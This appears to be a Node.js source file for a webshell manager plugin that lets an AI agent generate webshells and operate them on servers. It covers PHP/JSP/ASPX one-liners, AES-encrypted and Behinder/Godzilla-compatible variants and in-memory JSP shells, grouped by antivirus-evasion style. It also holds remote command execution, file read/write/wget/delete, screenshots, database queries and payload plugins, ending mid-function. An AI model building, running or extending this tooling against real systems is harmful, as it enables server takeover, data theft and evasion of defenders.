
// ── 平台数据根（$DSH_HOME）────────────────────────────────────────────
// 宿主按 $DSH_HOME 装配 profiles/会话/存储；插件一律跟随，避免「一半落 A 一半落 B」。
// 未设置时等价于 ~/.dsh，故对既有用户是零行为变更。
const DSH_HOME = process.env.DSH_HOME || path.join(os.homedir(), ".dsh");
// dsh-webshell-mgr「webshell 管理」宿主插件：
//   1) Web 通道：/dsh-webshell-mgr 前缀路由（同源信任栅栏）——连接/执行/文件/数据库/
//      生成器/插件/台账 RPC；
//   2) 模型工具面：webshell_generate / connect / list / exec / file / db /
//      plugin_list / plugin_run 八件——执行时解析 composedPreset，仅五安全模式放行
//      （redteam / pentest / attack-defense / av-evasion / ctf-solver）；
//   3) 存储：独立 SQLite ~/.dsh/webshell-mgr/webshell.db + generated/ 产物目录 +
//      plugins/ 用户载荷插件目录；
//   4) MCP：同核 stdio 服务在 mcp/server.mjs（外部 harness 用，dsh 会话内走本工具面）。
//
// 授权边界：仅授权测试环境使用；所有操作入 op_log 台账（清痕对账用）。
// 不走 connection.rpc（部分 fiber 上注册 webServer 路由会静默 405——hunter/results 同款结论）。

import path from "node:path";
import crypto from "node:crypto";
import os from "node:os";
import z from "@deepseek-ai/schemastery";
import { onVolatileUpdate, plainConfig, readSettingsSection } from "dsh-saker/settings-compat";
import { defineTool } from "@deepseek-ai/dsh-tools";
import { openStore, saveConn, listConns, getConn, deleteConn, recordProbe, getState, setState, listDbProfiles, saveDbProfile, deleteDbProfile, recordGeneration, listGenerations, logOp, listOps } from "./store.js";
import { protocolMeta, detectProtocol, probeConnection } from "./protocol/registry.js";
import * as cap from "./protocol/capabilities.js";
import { GEN_KINDS, makeAndSave, importFromFile, GEN_DIR } from "./generators.js";
import { listPlugins, getPlugin, runPlugin, checkRunnable } from "./plugins-registry.js";
import { readFileSync, mkdirSync, writeFileSync, existsSync, unlinkSync as fsUnlink, readdirSync, renameSync } from "node:fs";
import { join } from "node:path";

const volatile = (schema) => typeof schema?.volatile === "function" ? schema.volatile() : schema;

const name = "dsh-webshell-mgr";
const inject = ["tools", "webServer", "webRuntime", "agentPresets"];

const ROUTE_PATH = "/dsh-webshell-mgr";
/** 进程级 CSRF token：GET <route>/csrf 由同源页取走（跨源响应不可读），POST 须回带 x-dsh-csrf 头。 */
const CSRF_TOKEN = crypto.randomBytes(24).toString("hex");
export function checkCsrf(req, token) {
	return String(req?.headers?.["x-dsh-csrf"] ?? "") === String(token ?? "");
}
const BASE_DIR = path.join(DSH_HOME, "webshell-mgr");
const DB_PATH = path.join(BASE_DIR, "webshell.db");
const WS_SETTINGS_FILE = path.join(BASE_DIR, "settings.json");

// 生成目录（genDir）策略：插件自有 settings.json 持久化（写盘即回，绝不挂 UI）；
// genDir 为空时按候选探测（存在即直接用），优先级：
//   1) 环境变量 DSH_WEBSHELL_DIR（部署侧显式指定，最适合工具库集中管理）
//   2) 从 sec-config「工具根目录」（settings.yaml sec-config.roots / tools 路径）派生的
//      WebShell 相关子目录 —— 本机工具库集中管理时无需再配环境变量
//   3) 用户主目录下的常见 WebShell 存放位置
// 候选一律运行时派生，不硬编码任何机器专属路径；全不存在则回退 BASE_DIR。
/** 从任意文件路径反推其所在目录，用于 sec-config tools/entries 的 path 字段。 */
function dirOf(p) {
	try {
		const s = String(p || "").trim();
		if (!s) return "";
		return path.dirname(path.resolve(s));
	} catch { return "" }
}
/** 读取 sec-config 的工具根目录（settings 不可用时返回空数组）。 */
function secConfigRoots(settings) {
	const out = [];
	try {
		const sec = readSettingsSection(settings, "sec-config", {});
		const push = (v) => {
			const str = String(v || "").trim().replace(/[\\/]+$/, "");
			if (str) out.push(str);
		};
		if (Array.isArray(sec.roots)) sec.roots.forEach(push);
		if (Array.isArray(sec.scanRoots)) sec.scanRoots.forEach(push);
	} catch { /* ignore */ }
	return out;
}
/** 读取 sec-config 已登记工具/条目的所在目录（用于有人直接把 genDir 指到马目录的场景）。 */
function secConfigToolDirs(settings) {
	const out = [];
	try {
		const sec = readSettingsSection(settings, "sec-config", {});
		if (sec.tools && typeof sec.tools === "object") Object.values(sec.tools).forEach((v) => out.push(dirOf(v)));
		if (Array.isArray(sec.entries)) sec.entries.forEach((e) => out.push(dirOf(e && e.path)));
	} catch { /* ignore */ }
	return out.filter(Boolean);
}
function wsGenCandidates(settings) {
	const out = [];
	const push = (p) => { if (p) out.push(path.resolve(p)); };
	const env = String(process.env.DSH_WEBSHELL_DIR || "").trim();
	if (env) push(env);
	// 工具根目录下的 WebShell 专用子目录（优先，避免裸根目录抢先命中）
	const subs = ["01-WebShell管理\\WebShell", "01-WebShell管理", "WebShell", "webshell", "shells"];
	for (const root of secConfigRoots(settings)) for (const sub of subs) push(path.join(root, sub));
	// 已登记工具所在目录（有人把 genDir 直接指到马目录时）
	for (const d of secConfigToolDirs(settings)) push(d);
	// 工具根目录本身（兜底，排在子目录之后）
	for (const root of secConfigRoots(settings)) push(root);
	// 用户主目录常见位置
	push(path.join(os.homedir(), "WebShell"));
	push(path.join(os.homedir(), "webshell"));
	push(path.join(os.homedir(), "shells"));
	return out;
}
let WS_CFG = { genDir: "", templates: {}, selfShells: [] };
export const Config = volatile(z.object({
	genDir: z.string().default(""),
}));
const WS_SCHEMA = Config;
function loadWsCfg() {
	try {
		const j = JSON.parse(readFileSync(WS_SETTINGS_FILE, "utf8"));
		WS_CFG = {
			genDir: typeof j.genDir === "string" ? j.genDir : "",
			templates: j.templates && typeof j.templates === "object" ? j.templates : {},
			selfShells: Array.isArray(j.selfShells) ? j.selfShells : [],
		};
	} catch { WS_CFG = { genDir: "", templates: {}, selfShells: [] }; }
	return WS_CFG;
}
function saveWsCfg() {
	// 原子写：这份配置里装着**用户自己的马库清单**（selfShells）与生成目录。
	// 直写时的半截 JSON 会让 loadWsCfg 走 catch → WS_CFG 复位成空默认值，
	// 用户的马库清单**静默清空**（磁盘异常只降级、不报错，所以完全没有提示）。
	try {
		mkdirSync(BASE_DIR, { recursive: true });
		const payload = JSON.stringify({ genDir: WS_CFG.genDir || "", templates: WS_CFG.templates || {}, selfShells: WS_CFG.selfShells || [] }, null, 2);
		const tmp = `${WS_SETTINGS_FILE}.tmp-${process.pid}-${Math.random().toString(36).slice(2, 8)}`;
		writeFileSync(tmp, payload, "utf8");
		renameSync(tmp, WS_SETTINGS_FILE);
	} catch { /* 磁盘异常仅降级 */ }
}
/** 形态模板默认：显式 raw 字段优先；模板非空次之；其余交给 generate 随机/默认。 */
function genWithTpl(kind, raw) {
	const tpl = (WS_CFG.templates && WS_CFG.templates[kind]) || {};
	const norm = {};
	for (const [snake, camel] of [["password", "password"], ["pass_param", "passParam"], ["cmd_param", "cmdParam"], ["secret_key", "secretKey"]]) {
		if (raw && typeof raw[snake] === "string" && raw[snake] !== "") norm[camel] = raw[snake];
	}
	for (const camel of ["password", "passParam", "cmdParam", "secretKey"]) {
		if (raw && typeof raw[camel] === "string" && raw[camel] !== "") norm[camel] = raw[camel];
		else if (tpl && typeof tpl[camel] === "string" && tpl[camel] !== "") norm[camel] = tpl[camel];
	}
	return { ...(raw || {}), ...norm };
}
/** 绕过形式（二级分类，渗透/免杀视角）——语言下按此分组。 */
const OBF_ORDER = [
	["minimal", "极简一句话（特征最少）"],
	["passgate", "口令门 + 命令通道（基础防护）"],
	["encrypted", "加密通道（自研 AES 传输）"],
	["cloak", "生态伪装（冰蝎 / 哥斯拉兼容）"],
	["memory", "内存执行（无文件 / 访问即注入）"],
];
const OBF_OF_KIND = {
	"php-oneliner": "minimal",
	"php-basic": "passgate", "jsp-basic": "passgate", "aspx-basic": "passgate", "asp-basic": "passgate",
	"php-aes1": "encrypted", "php-aes2": "encrypted", "jsp-aes1": "encrypted", "aspx-aes1": "encrypted",
	"php-behinder": "cloak", "php-godzilla": "cloak", "jsp-behinder": "cloak", "jsp-godzilla": "cloak", "aspx-behinder": "cloak", "aspx-godzilla": "cloak",
	"jsp-mem-filter": "memory",
};
function obfOf(kind) { return OBF_OF_KIND[kind] || "passgate"; }
/** 该形态可自定义的模板字段。 */
function fieldsOf(kind) {
	const f = [];
	if (kind.includes("-oneliner")) f.push({ key: "passParam", label: "口令 POST 参数名", hint: "默认 pass（留空=默认）" });
	if (kind.includes("-basic")) f.push({ key: "password", label: "连接口令", hint: "留空=生成时随机" }, { key: "cmdParam", label: "命令参数名", hint: "默认 cmd（留空=默认）" }, { key: "passParam", label: "口令 POST 参数名", hint: "默认 pass（留空=默认）" });
	if (kind.includes("-behinder") || kind.includes("-mem-filter")) f.push({ key: "password", label: "连接口令（key=md5(口令)[0:16]）", hint: "留空=生成时随机" });
	if (kind.includes("-godzilla")) f.push({ key: "password", label: "口令/密钥源", hint: "哥斯拉型：密钥缺省取口令" }, { key: "passParam", label: "口令 POST 参数名", hint: "默认 pass（留空=默认）" });
	return f;
}
/** 模板目录树：语言 → 绕过形式组 → 形态。 */
function catalogTree() {
	const langs = [];
	const order = { php: "PHP", jsp: "JSP", aspx: "ASPX", asp: "ASP" };
	for (const [lang, label] of Object.entries(order)) {
		const items = Object.entries(GEN_KINDS).filter(([, m]) => m.lang === lang).map(([kind, m]) => ({
			kind, label: m.label, ext: m.ext,
			obf: obfOf(kind),
			fields: fieldsOf(kind),
			values: ((WS_CFG.templates && WS_CFG.templates[kind]) || {}),
			customized: Boolean(WS_CFG.templates && WS_CFG.templates[kind]),
		}));
		if (!items.length) continue;
		const groups = [];
		for (const [id, gLabel] of OBF_ORDER) {
			const gItems = items.filter((i) => i.obf === id);
			if (gItems.length) groups.push({ obf: id, label: gLabel, items: gItems });
		}
		langs.push({ lang, label, items, groups });
	}
	return langs;
}
/** settings 服务句柄：由 inject 阶段写入，供 genBase 派生候选目录（未就绪时为 null）。 */
let WS_SETTINGS = null;
function defaultGenDir() {
	try {
		for (const c of wsGenCandidates(WS_SETTINGS)) {
			if (existsSync(c)) return path.resolve(c);
		}
	} catch { /* ignore */ }
	return "";
}
function genBase() {
	// 目录策略：设置的自定义 genDir 优先；留空则自动探测本机 WebShell 目录，再无则 BASE_DIR。
	const d = String(WS_CFG.genDir ?? "").trim();
	if (d) return path.resolve(d);
	return (defaultGenDir() || BASE_DIR);
}

/** 「目录即库」的唯一真源：扫描 genBase() 内的马文件，与已登记元数据合并。
 *
 *  为什么必须收敛成一处：设置页走 `self-list` RPC 读的是目录扫描结果（界面上能看到
 *  「目录内（未登记）」条目），而模型工具 `webshell_library_list` 原先只读
 *  `WS_CFG.selfShells` 元数据。两者不同源时，手工拷进目录的马**界面看得见、模型报
 *  0 个**——实测踩到：目录里 17 个马，模型回复「自有马 0 个」。列举逻辑不许再各写一份。 */
const LIB_SHELL_EXTS = [".php", ".jsp", ".jspx", ".jspa", ".aspx", ".asp", ".asmx", ".ashx", ".py", ".cgi", ".war", ".txt.php"];
function guessShellLang(name) {
	const l = String(name).toLowerCase();
	if (l.includes(".jsp")) return "JSP";
	if (l.includes(".aspx") || l.includes(".asmx") || l.includes(".ashx")) return "ASPX";
	if (l.includes(".asp")) return "ASP";
	if (l.includes(".py") || l.includes(".cgi")) return "其他";
	return "PHP";
}
function listLibraryShells(dirOverride) {
	// dirOverride 仅供测试传入固定目录；生产路径一律走 genBase() 的探测结果。
	const dir = dirOverride ? path.resolve(dirOverride) : genBase();
	const recByFile = new Map((WS_CFG.selfShells || []).map((x) => [x.file, x]));
	const shells = [];
	let entries = [];
	try { entries = readdirSync(dir, { withFileTypes: true }); } catch { entries = []; }
	for (const e of entries) {
		if (!e.isFile()) continue;
		const lower = e.name.toLowerCase();
		if (lower === "readme.md") continue;
		if (lower.endsWith(".part") || lower.endsWith(".md")) continue;
		if (!LIB_SHELL_EXTS.some((ex) => lower.endsWith(ex))) continue;
		const rec = recByFile.get(e.name);
		shells.push({
			id: rec ? rec.id : "dir-" + e.name,
			name: rec ? rec.name : e.name.replace(/\.(php|jsp|jspx|jspa|aspx|asp|asmx|ashx|py|cgi|war)$/i, ""),
			lang: (rec && rec.lang) || guessShellLang(e.name),
			obf: (rec && rec.obf) || "（未登记）",
			file: e.name,
			password: (rec && rec.password) || "",
			registered: !!rec,
		});
	}
	shells.sort((a, b) => a.file.localeCompare(b.file));
	return { dir, shells };
}

/** 按 name / file / id 在库里定位一个马（含未登记的目录条目）。 */
function findLibraryShell(key, dirOverride) {
	const k = String(key ?? "");
	if (!k) return null;
	return listLibraryShells(dirOverride).shells.find((s) => s.name === k || s.file === k || s.id === k) || null;
}

/** 覆盖写用户文件前保留的份数上限。 */
const BACKUP_KEEP = 5;

/**
 * 覆盖写用户文件前先留一份备份，返回备份路径（没得备份时返回空串）。
 *
 * 为什么必须做：`self-content-set` 是直接 `writeFileSync` 到用户的 WebShell 目录，
 * `jsp_antsword.jsp` 覆盖成了测试字符串，翻遍本机没有任何副本可还原，
 * 最后只能按同目录 JDK9 孪生文件重写一份「功能等价但不是原字节」的版本。
 * 备份放同目录 `.backups/`（目录条目不会被库列表当成马），每个文件最多留 BACKUP_KEEP 份。
 */
export function backupBeforeWrite(dir, name) {
	const src = path.join(dir, name);
	if (!existsSync(src)) return "";
	const backupDir = path.join(dir, ".backups");
	try {
		mkdirSync(backupDir, { recursive: true });
		// 时间戳必须带毫秒 + 随机尾巴：只到「秒」的话，同一秒内连续保存会生成**同名**备份，
		// 后一次把前一次覆盖掉 —— 实测连写 7 次只剩 1 份（保留策略形同虚设）。
		const stamp = new Date().toISOString().replace(/[-:T]/g, "").slice(0, 17)
			+ "-" + crypto.randomBytes(2).toString("hex");
		const dest = path.join(backupDir, `${name}.${stamp}.bak`);
		writeFileSync(dest, readFileSync(src));
		const mine = readdirSync(backupDir).filter((f) => f.startsWith(name + ".")).sort();
		for (const old of mine.slice(0, Math.max(0, mine.length - BACKUP_KEEP))) {
			try { fsUnlink(path.join(backupDir, old)); } catch { /* 清理旧备份失败不影响本次保存 */ }
		}
		return dest;
	} catch {
		return ""; // 备份失败不阻断保存：用户此刻的意图是写入，但要如实回报没有备份
	}
}
loadWsCfg(); // 模块加载即读入自有配置（tools 端点可能在 settings 层就绪前被调用）
const MAX_BODY = 8 * 1024 * 1024;
const MAX_READ = 4 * 1024 * 1024;
const ALLOWED_MODES = ["pentest"];
const MODE_LABEL = { pentest: "渗透测试模式" };

let store;
function theStore() {
	if (store === undefined) store = openStore(DB_PATH);
	return store;
}
export function closeSharedStore() {
	if (store === undefined) return;
	try { store.close(); } finally { store = undefined; }
}

//#region 通用逻辑（路由与工具共用）

function connOrThrow(id) {
	const conn = getConn(theStore(), id);
	if (!conn) throw new Error(`连接 ${id} 不存在`);
	return conn;
}

/** 连接（自动识别 + 登记或刷新既有）。 */
export function connectSpec(p = {}) {
	return {
		url: String(p.url ?? "").trim(),
		password: String(p.password ?? ""),
		secretKey: String(p.secretKey ?? p.secret_key ?? ""),
		passParam: String(p.passParam ?? p.pass_param ?? "pass"),
		cmdParam: String(p.cmdParam ?? p.cmd_param ?? "cmd"),
		method: p.method === "get" ? "get" : "post",
		timeoutMs: Number(p.timeoutMs) || 8000
	};
}

async function connectCore(p) {
	const spec = connectSpec(p);
	if (!spec.url) throw new Error("url 不能为空");
	const result = await detectProtocol(spec);
	if (!result.hit) {
		const attempted = result.attempts.map((a) => `${a.protocol}(${a.error})`).join("；");
		throw new Error(`${result.error}。已试：${attempted}`);
	}
	// 登记或刷新（同 URL 复用既有连接）
	const existing = listConns(theStore()).find((c) => c.url === spec.url);
	const saved = saveConn(theStore(), {
		id: existing?.id,
		name: String(p.name ?? "") || existing?.name || new URL(spec.url).hostname,
		url: spec.url,
		protocol: result.protocol,
		shell_lang: result.shellLang,
		exec_mode: result.execMode || (existing?.exec_mode ?? "system"),
		pass_param: result.protocol.startsWith("cmd") ? spec.passParam : (existing?.pass_param ?? spec.passParam),
		cmd_param: result.protocol === "cmd-system" ? spec.cmdParam : (existing?.cmd_param ?? spec.cmdParam),
		password: spec.password,
		secret_key: spec.secretKey,
		method: spec.method,
		os: result.os,
		headers: existing?.headers ?? {}
	});
	recordProbe(theStore(), saved.id, { status: "ok", basicInfo: result.basicInfo, os: result.os });
	logOp(theStore(), saved.id, "connect", `${result.protocol}/${result.shellLang}/os=${result.os}`);
	cap.invalidateConn(saved.id);
	return { conn: publicConn(saved), detection: result };
}

/** 对外连接视图（凭据不回传明文，只带尾 4 位）。 */
function publicConn(c) {
	const { password, secret_key, ...rest } = c;
	return {
		...rest,
		secretKey: secret_key,
		passwordSet: Boolean(password),
		passwordTail: password.length > 4 ? "…" + password.slice(-4) : (password ? "…" : "")
	};
}

async function execCore(connId, command) {
	const conn = connOrThrow(connId);
	const cmd = String(command ?? "").trim();
	if (!cmd) throw new Error("命令为空");
	const output = await cap.runCommand(conn, cmd);
	logOp(theStore(), conn.id, "exec", String(command ?? "").slice(0, 500));
	return { output };
}

async function fileCore(connId, action, a = {}) {
	const conn = connOrThrow(connId);
	switch (action) {
		case "ls": {
			const r = await cap.listDir(conn, String(a.path ?? ""));
			logOp(theStore(), conn.id, "file.ls", String(a.path ?? ""));
			return { entries: r };
		}
		case "read": {
			const buf = await cap.readFile(conn, String(a.path ?? ""));
			if (buf.length > MAX_READ) throw new Error(`文件过大（${buf.length} > ${MAX_READ} 字节）——用下载分段`);
			logOp(theStore(), conn.id, "file.read", String(a.path ?? ""));
			return { b64: buf.toString("base64"), size: buf.length };
		}
		case "write": {
			const buf = Buffer.from(String(a.b64 ?? ""), "base64");
			const r = await cap.writeFile(conn, String(a.path ?? ""), buf);
			logOp(theStore(), conn.id, "file.write", `${a.path} (${buf.length}B)`);
			return r;
		}
		case "mkdir": case "delete": case "delete-dir": case "mv": case "copy": case "chmod": case "touch": case "stat": case "wget": case "hash": case "roots": {
			const r = await cap.fileAction(conn, action, a);
			logOp(theStore(), conn.id, "file." + action, JSON.stringify(a).slice(0, 300));
			return r;
		}
		case "zip": case "unzip": {
			if (conn.protocol !== "behinder-java") throw new Error("ZIP 需 behinder-java 通道（java.util.zip 载荷）——其余通道走命令翻译（zip/unzip 命令）");
			const r = await cap.zipAction(conn, action, String(a.path ?? ""), String(a.to ?? ""));
			logOp(theStore(), conn.id, "file." + action, `${a.path} → ${a.to}`);
			return { ok: true, output: r };
		}
		case "shot": {
			const png = await cap.screenshot(conn);
			const name = `shot-${Date.now().toString(36)}.png`;
			const dir = join(GEN_DIR(genBase()));
			mkdirSync(dir, { recursive: true });
			const filePath = join(dir, name);
			writeFileSync(filePath, png);
			logOp(theStore(), conn.id, "file.shot", filePath);
			return { ok: true, filePath, size: png.length };
		}
		default: throw new Error(`未知文件操作 ${action}`);
	}
}

/** 档案 → JDBC 参数（驱动类名映射，目标机需自带对应驱动 jar）。 */
function jdbcArgsOf(profile) {
	const host = String(profile.host ?? "127.0.0.1");
	const port = String(profile.port ?? "");
	const db = String(profile.database ?? "");
	const map = {
		mysql: {
			url: `jdbc:mysql://${host}${port ? ":" + port : ""}/${db}?useSSL=false&allowPublicKeyRetrieval=true&characterEncoding=utf8`,
			driver: "com.mysql.cj.jdbc.Driver"
		},
		mssql: {
			url: `jdbc:sqlserver://${host}${port ? ":" + port : ""};databaseName=${db};encrypt=false`,
			driver: "com.microsoft.sqlserver.jdbc.SQLServerDriver"
		},
		pgsql: {
			url: `jdbc:postgresql://${host}${port ? ":" + port : ""}/${db}`,
			driver: "org.postgresql.Driver"
		},
		oracle: {
			url: `jdbc:oracle:thin:@${host}${port ? ":" + port : ""}${db ? ":" + db : ""}`,
			driver: "oracle.jdbc.driver.OracleDriver"
		}
	};
	const m = map[profile.type] ?? map.mysql;
	return { url: m.url, username: String(profile.username ?? ""), password: String(profile.password ?? ""), driver: m.driver };
}

/** 档案 → ADO.NET 参数（连接串按引擎拼装；驱动探测在载荷侧）。 */
function adonetArgsOf(profile) {
	const host = String(profile.host ?? "127.0.0.1");
	const port = String(profile.port ?? "");
	const db = String(profile.database ?? "");
	if (profile.type === "sqlite") return { u: `Data Source=${db};Version=3` };
	if (profile.type === "mssql") return { u: `Server=${host}${port ? "," + port : ""};Database=${db};User ID=${profile.username ?? ""};Password=${profile.password ?? ""};Integrated Security=false` };
	if (profile.type === "pgsql") return { u: `Host=${host};Port=${port || "5432"};Username=${profile.username ?? ""};Password=${profile.password ?? ""};Database=${db}`, d: "Npgsql", t: "Npgsql.NpgsqlConnection" };
	// mysql 默认（MySql.Data 在目标 bin/GAC）
	return { u: `Server=${host};Port=${port || "3306"};Database=${db};Uid=${profile.username ?? ""};Pwd=${profile.password ?? ""}` };
}

async function dbCore(connId, action, a = {}) {
	const conn = connOrThrow(connId);
	if (action === "profiles") {
		// 凭据不回传明文——只给 passwordSet 标志（与连接视图同口径）
		return { profiles: listDbProfiles(theStore(), connId).map(({ password, ...rest }) => ({ ...rest, passwordSet: Boolean(password) })) };
	}
	if (action === "profile.save") return { profile: saveDbProfile(theStore(), connId, a) };
	if (action === "profile.delete") { deleteDbProfile(theStore(), connId, String(a.id ?? "")); return { ok: true }; }
	if (action === "enum") {
		if (conn.protocol !== "behinder-java") throw new Error("数据源枚举需 behinder-java 通道（Tomcat JNDI 反射载荷）");
		const r = await cap.enumDataSources(conn);
		logOp(theStore(), conn.id, "db.enum", `${(r.resources ?? []).length} resources`);
		return r;
	}
	const profile = listDbProfiles(theStore(), connId).find((x) => x.id === String(a.profileId ?? ""));
	if (!profile) throw new Error("数据库档案不存在——先 profile.save");
	const conn2 = conn;
	// behinder-aspx 通道：U 载荷走反射 ADO.NET（目标 bin/GAC 驱动）
	if (conn.protocol === "behinder-aspx") {
		const D = adonetArgsOf(profile);
		switch (action) {
			case "dbs": case "tables": case "tableinfo":
				throw new Error("ASPX 通道暂列库/表走 SQL 查询（如 sqlite: SELECT name FROM sqlite_master；mysql: SHOW DATABASES）");
			case "exec": {
				const { sendAsm } = await import("./protocol/behinder-aspx.js");
				let out;
				try { out = JSON.parse(await sendAsm(conn, "db", D)); }
				catch (e) { throw new Error(`SQL 执行失败：${e.message}`); }
				logOp(theStore(), conn.id, "db.exec", String(a.sql ?? "").slice(0, 300) + "(ado.net)");
				return out;
			}
			default: throw new Error(`未知数据库操作 ${action}`);
		}
	}
	// behinder-java 通道：WsmDb 载荷走 JDBC（目标应用自带驱动 jar 即可直连）
	if (conn.protocol === "behinder-java") {
		const D = jdbcArgsOf(profile);
		switch (action) {
			case "dbs": {
				const r = await cap.javaDb(conn, "catalogs", D);
				if (r.error) throw new Error(`库列表失败：${r.error}`);
				logOp(theStore(), conn.id, "db.dbs", profile.type + "(jdbc)");
				return { databases: r };
			}
			case "tables": {
				const r = await cap.javaDb(conn, "tables", { ...D, database: String(a.database ?? profile.database ?? "") });
				if (r.error) throw new Error(`表列表失败：${r.error}`);
				logOp(theStore(), conn.id, "db.tables", `${a.database ?? profile.database}(jdbc)`);
				return { tables: (Array.isArray(r) ? r : []).map((t) => t.name) };
			}
			case "tableinfo": {
				const r = await cap.javaDb(conn, "columns", { ...D, database: String(a.database ?? profile.database ?? ""), table: String(a.table ?? "") });
				if (r.error) throw new Error(`表结构失败：${r.error}`);
				return { columns: r };
			}
			case "exec": {
				const r = await cap.javaDb(conn, "exec", { ...D, sql: String(a.sql ?? "") });
				logOp(theStore(), conn.id, "db.exec", String(a.sql ?? "").slice(0, 300) + "(jdbc)");
				if (r.error) throw new Error(`SQL 执行失败：${r.error}`);
				return r;
			}
			default: throw new Error(`未知数据库操作 ${action}`);
		}
	}
	switch (action) {
		case "dbs": {
			const dbs = await cap.dbDatabases(conn2, profile);
			logOp(theStore(), conn.id, "db.dbs", profile.type);
			return { databases: dbs };
		}
		case "tables": {
			const tables = await cap.dbTables(conn2, profile, String(a.database ?? ""));
			logOp(theStore(), conn.id, "db.tables", `${a.database ?? profile.database}`);
			return { tables };
		}
		case "tableinfo": {
			const r = await cap.dbTableInfo(conn2, profile, String(a.database ?? ""), String(a.table ?? ""));
			return r;
		}
		case "exec": {
			const r = await cap.dbQuery(conn2, profile, String(a.sql ?? ""));
			logOp(theStore(), conn.id, "db.exec", String(a.sql ?? "").slice(0, 300));
			return r;
		}
		default: throw new Error(`未知数据库操作 ${action}`);
	}
}

export function genCore(action, a = {}, storeOverride) {
	const getStore = () => storeOverride ?? theStore();
	switch (action) {
		case "kinds": return { kinds: GEN_KINDS, protocols: protocolMeta() };
		case "catalog": return { langs: catalogTree() };
		case "tpl-set": {
			const kind = String(a.kind ?? "");
			if (!GEN_KINDS[kind]) throw new Error("未知生成类型 " + kind);
			WS_CFG.templates = WS_CFG.templates || {};
			const cur = WS_CFG.templates[kind] || {};
			for (const key of ["password", "passParam", "cmdParam", "secretKey", "encoding"]) {
				if (a[key] === undefined) continue;
				const v = typeof a[key] === "string" ? a[key].trim() : "";
				if (v === "") delete cur[key]; else cur[key] = v;
			}
			if (Object.keys(cur).length === 0) delete WS_CFG.templates[kind];
			else WS_CFG.templates[kind] = cur;
			saveWsCfg();
			logOp(getStore(), "", "tpl.set", `${kind} ${JSON.stringify(cur)}`);
			return { ok: true, kind, values: cur };
		}
		case "list": return { generations: listGenerations(getStore()) };
		case "make": {
			const item = makeAndSave(genBase(), String(a.kind ?? ""), genWithTpl(String(a.kind ?? ""), a));
			const rec = recordGeneration(getStore(), { name: item.name, lang: item.lang, kind: item.kind, filePath: item.filePath, meta: { password: item.password, passParam: item.passParam, cmdParam: item.cmdParam, connHint: item.connHint } });
			logOp(getStore(), "", "gen.make", `${item.kind} → ${item.filePath}`);
			return { generation: rec, password: item.password, connHint: item.connHint, content: item.content };
		}
		case "import": {
			const item = importFromFile(genBase(), String(a.path ?? ""), a);
			const rec = recordGeneration(getStore(), { name: item.name, lang: item.lang, kind: "import", filePath: item.filePath, meta: {} });
			return { generation: rec, content: item.content };
		}
		case "read": {
			const rec = listGenerations(getStore()).find((g) => g.id === String(a.id ?? ""));
			if (!rec) throw new Error("产物不存在");
			return { generation: rec, content: readFileSync(rec.file_path, "utf8") };
		}
		case "delete": {
			const id = String(a.id ?? "");
			const rec = listGenerations(getStore()).find((g) => g.id === id);
			if (!rec) throw new Error("产物不存在");
			getStore().deleteGeneration.run(id);
			return { ok: true };
		}
		default: throw new Error(`未知生成操作 ${action}`);
	}
}

async function pluginsCore(action, a = {}) {
	switch (action) {
		case "list": {
			const plugins = listPlugins(path.join(BASE_DIR, "plugins")).map((p) => ({ name: p.name, version: p.version, type: p.type, langs: p.langs, protocols: p.protocols, params: p.params, origin: p.origin }));
			return { plugins, dir: path.join(BASE_DIR, "plugins") };
		}
		case "check": {
			const plugin = getPlugin(path.join(BASE_DIR, "plugins"), String(a.name ?? ""));
			if (!plugin) throw new Error("插件不存在");
			const conn = connOrThrow(String(a.connId ?? ""));
			return { blocker: await checkRunnable(conn, plugin) };
		}
		case "run": {
			const plugin = getPlugin(path.join(BASE_DIR, "plugins"), String(a.name ?? ""));
			if (!plugin) throw new Error("插件不存在");
			const conn = connOrThrow(String(a.connId ?? ""));
			const params = typeof a.params === "object" && a.params ? a.params : {};
			const r = await runPlugin(conn, plugin, params);
			logOp(theStore(), conn.id, "plugin.run", `${plugin.name} ${JSON.stringify(params).slice(0, 200)}`);
			return { result: r };
		}
		default: throw new Error(`未知插件操作 ${action}`);
	}
}

//#endregion

//#region 模式门禁（工具面）

function sessionModeOf(ctx, exec) {
	const agent = exec?.agent;
	const id = agent?.session?.id;
	if (!id) return undefined;
	let preset;
	try { preset = ctx.agentPresets?.composedPreset?.(agent.ctx); } catch { /* 组合未就绪 */ }
	if (typeof preset !== "string") preset = agent?.session?.header?.agentPreset;
	return { id: String(id), mode: typeof preset === "string" ? preset : "" };
}

function modeGuard(ctx, exec) {
	const session = sessionModeOf(ctx, exec);
	if (!session) return { ok: false, error: "无法解析当前会话（工具需在会话内调用）" };
	if (!ALLOWED_MODES.includes(session.mode)) {
		return { ok: false, error: `webshell 工具面仅限${ALLOWED_MODES.map((m) => MODE_LABEL[m]).join("/")}调用（当前：${session.mode || "未识别模式"}）` };
	}
	return { ok: true };
}

//#endregion

//#region HTTP 通道

function hostOf(headers) {
	const h = headers?.host;
	return typeof h === "string" ? h : "";
}

function isLoopbackHostname(hostname) {
	if (hostname === "localhost" || hostname === "[::1]") return true;
	const parts = hostname.split(".");
	return parts.length === 4 && parts[0] === "127" && parts.every((p) => /^\d{1,3}$/.test(p) && Number(p) <= 255);
}

function isTrustedRequest(req, trustedHosts) {
	const host = hostOf(req.headers);
	if (host === "") return false;
	let hostUrl;
	try { hostUrl = new URL(`http://${host}`); } catch { return false; }
	const okHost = isLoopbackHostname(hostUrl.hostname) || (trustedHosts ?? []).some((t) => {
		try { return new URL(`http://${t}`).hostname === hostUrl.hostname; } catch { return false; }
	});
	if (!okHost) return false;
	const origin = req.headers?.origin;
	if (typeof origin === "string" && origin !== "null") {
		try {
			const originUrl = new URL(origin);
			if (originUrl.host !== hostUrl.host) return false; // 含端口：本机他端口页面的 Origin 不放行
		} catch { return false; }
	}
	return true;
}

function readBody(req) {
	return new Promise((resolve, reject) => {
		let size = 0;
		const chunks = [];
		req.on("data", (c) => {
			size += c.length;
			if (size > MAX_BODY) { reject(new Error("body too large")); req.destroy(); return; }
			chunks.push(c);
		});
		req.on("end", () => resolve(Buffer.concat(chunks).toString("utf8")));
		req.on("error", reject);
	});
}

export async function dispatch(ctx, st, endpoint, payload) {
	const p = payload ?? {};
	switch (endpoint) {
		case "meta": return { protocols: protocolMeta(), allowedModes: ALLOWED_MODES };
		case "conn.list": return { connections: listConns(st).map(publicConn) };
		case "conn.save": {
			const { validateProfile } = await import("./protocol/profile.js");
			const v = validateProfile(p.profile_json);
			if (!v.ok) throw new Error(v.error);
			const saved = saveConn(st, p);
			cap.invalidateConn(saved.id);
			return { conn: publicConn(saved) };
		}
		case "conn.delete": {
			const id = String(p.id ?? "");
